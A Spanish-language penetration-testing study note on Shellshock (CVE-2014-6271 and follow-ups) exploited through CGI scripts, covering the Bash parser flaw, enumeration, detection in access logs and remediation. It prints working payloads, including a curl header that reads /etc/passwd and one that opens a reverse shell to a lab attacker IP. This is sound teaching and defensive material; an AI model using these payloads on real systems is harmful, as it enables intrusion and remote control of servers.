---
tags:
  - Web/Red-Team
  - CGI
  - Pentesting/Explotacion
Descripción: "El mecanismo exacto del fallo de Bash, por qué CGI es el vector, las cinco CVEs que lo componen y por qué es el ataque más autoincriminatorio del tema"
Fecha de actualización: 2026-12-14
Nota previa: "[[00 - Ataque a Tomcat CGI]]"
Nota siguiente: "[[00 - Ataque a thick clients]]"
Area: "[[Common Applications.base|Common Applications]]"
---

Los scripts CGI (en `/cgi-bin/`, escritos en Perl, C, Bash…) corren en el contexto del servidor web (normalmente `www-data`). <mark style="background: #ADCCFFA6;">Shellshock (**CVE-2014-6271**) es un fallo en **Bash** (≤ 4.3)</mark>: al importar una definición de función desde una variable de entorno, ejecuta el código que va **después**. Los scripts CGx que invocan Bash exponen las cabeceras HTTP como variables de entorno → command injection por cabecera.

# El fallo, en una línea

```shell-session
$ env y='() { :;}; echo vulnerable-shellshock' bash -c "echo not vulnerable"
vulnerable-shellshock
not vulnerable
```

Bash interpreta `y='() { :;};'` como definición de función y —si es vulnerable— ejecuta lo que sigue. <mark style="background: #FFB8EBA6;">En un sistema parcheado solo imprime `not vulnerable`</mark> (y las funciones en variables deben prefijarse con `BASH_FUNC_`).

# Enumeración

```shell-session
$ gobuster dir -u http://10.129.204.231/cgi-bin/ -w /usr/share/wordlists/dirb/small.txt -x cgi
/access.cgi (Status: 200)
```

Un `curl` al script puede no devolver nada (parece defunto) pero sigue siendo explotable.

# Confirmar y explotar

La cabecera `User-Agent` (o `Referer`, `Cookie`) se refleja al entorno. Confirmar leyendo `/etc/passwd`:

```shell-session
$ curl -H 'User-Agent: () { :; }; echo ; echo ; /bin/cat /etc/passwd' http://10.129.204.231/cgi-bin/access.cgi
root:x:0:0:root:/root:/bin/bash
...
```

Reverse shell:

```shell-session
$ curl -H 'User-Agent: () { :; }; /bin/bash -i >& /dev/tcp/10.10.14.38/7777 0>&1' http://10.129.204.231/cgi-bin/access.cgi
# → nc -lvnp 7777  → www-data
```

# Mitigación

Actualizar Bash. En sistemas EOL puede requerir actualizar antes el gestor de paquetes; en **dispositivos IoT/embebidos** a veces no se puede → aislarlos de Internet o retirarlos (un firewall es solo un parche temporal).

> [!warning]+ Vigencia en 2026
> Shellshock es de 2014, pero <mark style="background: #FF5582A6;">sigue apareciendo en IoT, appliances viejos y sistemas legacy</mark> con CGI + Bash. Un foothold sencillo si encuentras `/cgi-bin/` en un objetivo así. Detección: `nmap --script http-shellshock`, `nuclei -tags shellshock`. Probar todas las cabeceras reflejadas contra cada script CGI.

# Por qué funciona: el mecanismo exacto

Merece precisión porque es un fallo elegante y se cuenta mal con frecuencia. <mark style="background: #ADCCFFA6;">Bash permite exportar **funciones** a procesos hijos, y lo hace codificándolas como variables de entorno</mark> cuyo valor empieza por `() {`. Al arrancar, Bash recorre el entorno, detecta ese patrón y evalúa el contenido para recrear la función.

El fallo es que el analizador **no se detenía al final de la definición**: seguía evaluando lo que viniera después del `}`. Así que:

```text
y='() { :;}; comando_arbitrario'
```

define una función vacía y, acto seguido, ejecuta `comando_arbitrario` — en el momento del arranque de Bash, antes de que ningún script haya corrido una sola línea.

> [!important]+
> La pieza que conecta esto con la web es **CGI**, y es lo que explica por qué el vector son las cabeceras HTTP. <mark style="background: #FFB86CA6;">La especificación de CGI obliga al servidor web a pasar los datos de la petición al script como **variables de entorno**</mark>: `HTTP_USER_AGENT`, `HTTP_REFERER`, `HTTP_COOKIE`, `QUERY_STRING`, y una por cada cabecera que llegue.
>
> Es decir: el atacante controla el contenido de variables de entorno del proceso, y el proceso es —o invoca a— Bash. No hace falta que el script esté escrito en Bash: <mark style="background: #8000E1A6;">basta con que sea un `#!/bin/sh` apuntando a Bash, o que un script en Perl o C llame a `system()`</mark>, porque eso arranca un Bash que hereda el entorno.
>
> Esa es la razón de que el alcance fuera tan grande en 2014 y de que siga apareciendo: el vector no es una aplicación concreta, es la combinación de dos piezas presentes en millones de sistemas.

## Las cinco CVEs, no una

Shellshock se arregló por partes, y el detalle importa cuando se evalúa un sistema parcheado a medias:

| CVE | Qué cubre |
| - | - |
| **CVE-2014-6271** | El fallo original |
| **CVE-2014-7169** | <mark style="background: #FF5582A6;">Bypass del primer parche</mark> |
| CVE-2014-7186 / 7187 | Desbordamientos en el analizador (`redir_stack`, bucles anidados) |
| CVE-2014-6277 / 6278 | Más bypasses de análisis incompleto |

La consecuencia práctica: <mark style="background: #FFB8EBA6;">un sistema que parcheó en septiembre de 2014 pero no volvió a actualizar puede seguir siendo vulnerable</mark> por 7169. La prueba de la sección anterior detecta el fallo original; para los bypasses hay variantes del mismo patrón.

# Telemetría

Lo que deja, y es mucho más de lo que suele contarse:

| Señal | Dónde |
| - | - |
| La cabecera maliciosa | <mark style="background: #FF5582A6;">**En el log de acceso del servidor web**, si registra `User-Agent`</mark> |
| El comando ejecutado | En el log también, porque va dentro de la cabecera |
| Proceso hijo anómalo | `httpd` o `apache2` lanzando `bash -i`, `curl`, `wget` |
| Conexión saliente | La shell inversa, en el log del cortafuegos |

> [!warning]+
> El formato de log combinado de Apache —el que está activo por defecto— **registra el `User-Agent` completo**. Eso significa que <mark style="background: #8000E1A6;">el payload de Shellshock, con el comando incluido, queda escrito literalmente en `access.log`</mark>.
>
> Es, con diferencia, el ataque más autoincriminatorio de todo este tema: no hace falta correlación ni EDR, basta con `grep '() {' /var/log/apache2/access.log`. Las reglas de detección llevan diez años incluyéndolo y cualquier WAF lo bloquea por firma.
>
> Para un operador eso tiene dos lecturas. En un sistema con monitorización, Shellshock es detección garantizada. Y en un sistema sin ella —que es donde se encuentra, porque los que quedan son appliances y IoT olvidados— no hay nadie leyendo ese log. La pregunta no es si deja rastro, es si alguien lo mira.

# Arsenal

| Herramienta | Para qué |
| - | - |
| `nmap --script http-shellshock` | Comprobación dirigida sobre una ruta CGI conocida; acepta `--script-args uri=` |
| `nuclei -tags shellshock` | Barrido sobre varias rutas y cabeceras |
| `gobuster` / `ffuf` con `-x cgi,sh,pl,py` | <mark style="background: #ADCCFFA6;">Encontrar los scripts, que es el paso que de verdad cuesta</mark> |
| `curl` a mano | La confirmación: control total sobre qué cabecera se usa |
| Metasploit `exploit/multi/http/apache_mod_cgi_bash_env_exec` | Explotación con *handler* integrado |

```shell-session
$ nmap -p80,443 --script http-shellshock --script-args uri=/cgi-bin/access.cgi 10.129.204.231
$ ffuf -u http://10.129.204.231/cgi-bin/FUZZ -w /usr/share/seclists/Discovery/Web-Content/CGIs.txt -e .cgi,.sh,.pl,.py -mc all -fc 404
$ nuclei -u http://10.129.204.231 -tags shellshock -severity critical
```

> [!important]+
> El matiz operativo que ahorra falsos negativos: <mark style="background: #FFB8EBA6;">hay que probar **cada cabecera contra cada script**</mark>. No todos los servidores exportan las mismas cabeceras al entorno, y algunos filtran `User-Agent` en el WAF pero no `Referer` ni cabeceras personalizadas. Una comprobación que solo usa `User-Agent` falla contra configuraciones que sí son vulnerables.
>
> Y un script CGI que devuelve una respuesta vacía o un error **sigue siendo explotable**: el payload se ejecuta al arrancar Bash, antes de que el script haga nada. Descartar un script porque "no hace nada" es el otro falso negativo frecuente.

> [!important]+ Para el informe
> 1. **Actualizar Bash.** Es la única corrección real, y hay que verificar que cubre las cinco CVEs, no solo la primera.
> 2. **Eliminar CGI** donde no sea imprescindible: `mod_cgi` y el CGI Servlet de Tomcat están desaconsejados desde hace años y casi nunca hacen falta.
> 3. **Si no se puede actualizar** —IoT, appliances, sistemas en fin de vida— la respuesta correcta es **retirar o aislar**, no un parche virtual. Una regla de WAF es contención temporal, no remediación: conviene decirlo así en el informe, porque se acepta como solución permanente con demasiada frecuencia.
> 4. **Alerta por `() {` en las cabeceras** del log de acceso. Coste nulo, cero falsos positivos.

Dejamos las apps web para las **aplicaciones de cliente pesado**: [[00 - Ataque a thick clients]].

> [!info]+ Fuentes
> - [RFC 3875 — The Common Gateway Interface (CGI) Version 1.1](https://www.rfc-editor.org/rfc/rfc3875), que define el paso de las cabeceras HTTP como variables de entorno `HTTP_*`.
> - [Red Hat — Shellshock: Bash vulnerability CVE-2014-6271](https://access.redhat.com/articles/1200223) y el [aviso de las CVEs posteriores](https://access.redhat.com/security/cve/CVE-2014-7169), que documentan el *bypass* del primer parche.
> - [GNU Bash — NEWS y changelog de las versiones 4.3.25 y posteriores](https://git.savannah.gnu.org/cgit/bash.git/tree/CHANGES) para la corrección del analizador.
> - [Nmap — `http-shellshock`](https://nmap.org/nsedoc/scripts/http-shellshock.html) (incluido el argumento `uri`).
> - Consultado 2026-12-14.
